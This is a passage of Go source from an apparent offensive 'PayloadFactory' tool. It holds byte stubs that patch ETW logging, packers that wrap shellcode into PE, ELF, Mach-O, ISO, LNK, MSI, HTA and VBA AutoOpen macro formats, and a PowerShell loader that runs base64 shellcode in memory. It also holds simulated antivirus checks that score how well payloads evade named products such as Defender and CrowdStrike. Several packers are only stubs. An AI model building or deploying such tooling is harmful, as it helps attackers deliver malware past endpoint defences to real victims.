			0xC6, 0x00, 0xC3, // mov byte [rax], 0xC3 (ret)
		}
	default:
		return []byte{0xB8, 0x00, 0x00, 0x00, 0x00, 0xC6, 0x00, 0xC3}
	}
}

func (f *PayloadFactory) etwPatchStub(arch Arch) []byte {
	switch arch {
	case ArchX64:
		return []byte{
			0x48, 0xB8, // movabs rax, EtwEventWrite
			0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
			0xC6, 0x00, 0xC3, // mov byte [rax], 0xC3 (ret)
		}
	default:
		return []byte{0xB8, 0x00, 0x00, 0x00, 0x00, 0xC6, 0x00, 0xC3}
	}
}

// --- Format packers ---

func (f *PayloadFactory) packPE(shellcode []byte, isDll bool) []byte {
	header := make([]byte, 512)
	copy(header[0:2], []byte("MZ"))
	binary.LittleEndian.PutUint32(header[60:64], 128) // e_lfanew
	copy(header[128:132], []byte("PE\x00\x00"))
	binary.LittleEndian.PutUint16(header[132:134], 0x8664) // AMD64
	binary.LittleEndian.PutUint16(header[134:136], 1)       // 1 section
	if isDll {
		binary.LittleEndian.PutUint16(header[150:152], 0x2022) // DLL characteristics
	} else {
		binary.LittleEndian.PutUint16(header[150:152], 0x0022) // EXE characteristics
	}
	return append(header, shellcode...)
}

func (f *PayloadFactory) packELF(shellcode []byte) []byte {
	header := make([]byte, 120)
	copy(header[0:4], []byte{0x7F, 'E', 'L', 'F'})
	header[4] = 2 // 64-bit
	header[5] = 1 // little-endian
	header[6] = 1 // ELF version
	header[7] = 0 // System V ABI
	binary.LittleEndian.PutUint16(header[16:18], 2)    // ET_EXEC
	binary.LittleEndian.PutUint16(header[18:20], 0x3E) // AMD64
	return append(header, shellcode...)
}

func (f *PayloadFactory) packMachO(shellcode []byte) []byte {
	header := make([]byte, 64)
	binary.LittleEndian.PutUint32(header[0:4], 0xFEEDFACF)   // MH_MAGIC_64
	binary.LittleEndian.PutUint32(header[4:8], 0x0100000C)    // CPU_TYPE_ARM64
	binary.LittleEndian.PutUint32(header[12:16], 0x00000002)  // MH_EXECUTE
	return append(header, shellcode...)
}

func (f *PayloadFactory) packPowerShell(shellcode []byte) []byte {
	b64 := base64.StdEncoding.EncodeToString(shellcode)
	script := fmt.Sprintf(`$b=[Convert]::FromBase64String('%s');`+
		`$p=[System.Runtime.InteropServices.Marshal]::AllocHGlobal($b.Length);`+
		`[System.Runtime.InteropServices.Marshal]::Copy($b,0,$p,$b.Length);`+
		`$t=[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($p,`+
		`[Func[IntPtr]]);$t.Invoke()`, b64)
	return []byte(script)
}

func (f *PayloadFactory) packHTA(shellcode []byte) []byte {
	b64 := base64.StdEncoding.EncodeToString(shellcode)
	hta := fmt.Sprintf(`<html><head><script language="VBScript">
Dim s:s="%s"
Dim b:b=decodeBase64(s)
</script></head><body></body></html>`, b64)
	return []byte(hta)
}

func (f *PayloadFactory) packVBA(shellcode []byte) []byte {
	var lines []string
	lines = append(lines, "Sub AutoOpen()")
	lines = append(lines, fmt.Sprintf("    Dim buf(%d) As Byte", len(shellcode)-1))
	for i, b := range shellcode {
		lines = append(lines, fmt.Sprintf("    buf(%d) = %d", i, b))
	}
	lines = append(lines, "End Sub")
	return []byte(strings.Join(lines, "\n"))
}

func (f *PayloadFactory) packISO(shellcode []byte) []byte {
	header := make([]byte, 32768+2048) // system area + primary volume descriptor
	copy(header[32769:32774], []byte("CD001"))
	header[32774] = 1
	payload := append(header, shellcode...)
	return payload
}

func (f *PayloadFactory) packIMG(shellcode []byte) []byte {
	img := make([]byte, 1474560) // 1.44MB floppy image
	copy(img[0:3], []byte{0xEB, 0x3C, 0x90})
	copy(img[512:], shellcode)
	return img
}

func (f *PayloadFactory) packLNK(shellcode []byte) []byte {
	header := make([]byte, 76)
	binary.LittleEndian.PutUint32(header[0:4], 0x0000004C) // header size
	copy(header[4:20], []byte{0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00,
		0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46}) // CLSID
	return append(header, shellcode...)
}

func (f *PayloadFactory) packMSI(shellcode []byte) []byte {
	header := make([]byte, 512)
	copy(header[0:8], []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}) // OLE magic
	return append(header, shellcode...)
}

// --- AV signature heuristics (simulated) ---

func (f *PayloadFactory) testDefender(data []byte) DetectionResult {
	return f.heuristicTest("Microsoft Defender", data,
		[][]byte{{0x4D, 0x5A}, {0x48, 0xB8}},
		[]string{"AmsiScanBuffer", "EtwEventWrite"})
}

func (f *PayloadFactory) testCrowdStrike(data []byte) DetectionResult {
	return f.heuristicTest("CrowdStrike Falcon", data,
		[][]byte{{0x0F, 0x05}, {0x0F, 0x34}},
		[]string{"NtAllocateVirtualMemory", "NtWriteVirtualMemory"})
}

func (f *PayloadFactory) testSentinelOne(data []byte) DetectionResult {
	return f.heuristicTest("SentinelOne", data,
		[][]byte{{0xFF, 0xD0}, {0xFF, 0xE0}},
		[]string{"CreateRemoteThread", "VirtualAllocEx"})
}

func (f *PayloadFactory) testCarbonBlack(data []byte) DetectionResult {
	return f.heuristicTest("Carbon Black", data,
		[][]byte{{0x0F, 0x05}},
		[]string{"WriteProcessMemory"})
}

func (f *PayloadFactory) testCortexXDR(data []byte) DetectionResult {
	return f.heuristicTest("Cortex XDR", data,
		[][]byte{{0x48, 0x8B}, {0x0F, 0x05}},
		[]string{"NtCreateThreadEx"})
}

func (f *PayloadFactory) testElastic(data []byte) DetectionResult {
	return f.heuristicTest("Elastic Security", data,
		[][]byte{{0xFF, 0x15}},
		[]string{"LoadLibrary", "GetProcAddress"})
}

func (f *PayloadFactory) testTrendMicro(data []byte) DetectionResult {
	return f.heuristicTest("Trend Micro", data,
		[][]byte{{0x4D, 0x5A}},
		[]string{"WinExec", "ShellExecute"})
}

func (f *PayloadFactory) testSophos(data []byte) DetectionResult {
	return f.heuristicTest("Sophos", data,
		[][]byte{{0xFC, 0x48}},
		[]string{"VirtualAlloc", "RtlMoveMemory"})
}

func (f *PayloadFactory) heuristicTest(engine string, data []byte, sigs [][]byte, apis []string) DetectionResult {
	detected := false
	score := 10.0
	var notes []string
	dataStr := string(data)

	for _, sig := range sigs {
		for i := range data {
			if i+len(sig) <= len(data) {
				match := true
				for j, b := range sig {
					if data[i+j] != b {
						match = false
						break
					}
				}
				if match {
					score -= 1.5
					notes = append(notes, fmt.Sprintf("sig match at offset %d", i))
				}
			}
		}
	}

	for _, api := range apis {
		if strings.Contains(dataStr, api) {
			score -= 2.0
			notes = append(notes, fmt.Sprintf("API string: %s", api))
			detected = true
		}
	}

	entropy := f.calcEntropy(data)
	if entropy > 7.5 {
		score -= 1.0
		notes = append(notes, fmt.Sprintf("high entropy: %.2f", entropy))
	}

	if score < 0 {
		score = 0
	}
	if score < 5 {
		detected = true
	}

	return DetectionResult{
		Engine:   engine,
		Detected: detected,
		Score:    score,
		Notes:    strings.Join(notes, "; "),
	}
}

func (f *PayloadFactory) calcEntropy(data []byte) float64 {
	if len(data) == 0 {
		return 0
	}
	var freq [256]float64
	for _, b := range data {
		freq[b]++
	}
	n := float64(len(data))
	entropy := 0.0
	for _, f := range freq {
		if f > 0 {
			p := f / n
			entropy -= p * (logBase2(p))
		}
	}
	return entropy
}

func logBase2(x float64) float64 {
	if x <= 0 {
		return 0
	}
	// ln(x)/ln(2)
	result := 0.0
	val := x
	for val < 1 {
		val *= 2
		result--
	}
	for val >= 2 {
		val /= 2
		result++
	}
	// Taylor series for ln(val) where val is in [1,2)
	t := (val - 1) / (val + 1)
	t2 := t * t
	sum := t
	term := t
	for i := 1; i < 20; i++ {
		term *= t2
		sum += term / float64(2*i+1)
	}
	result += 2 * sum / 0.6931471805599453 // ln(2)
	return result
}

func (f *PayloadFactory) generateID() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return fmt.Sprintf("pl_%s", hex.EncodeToString(b))
}
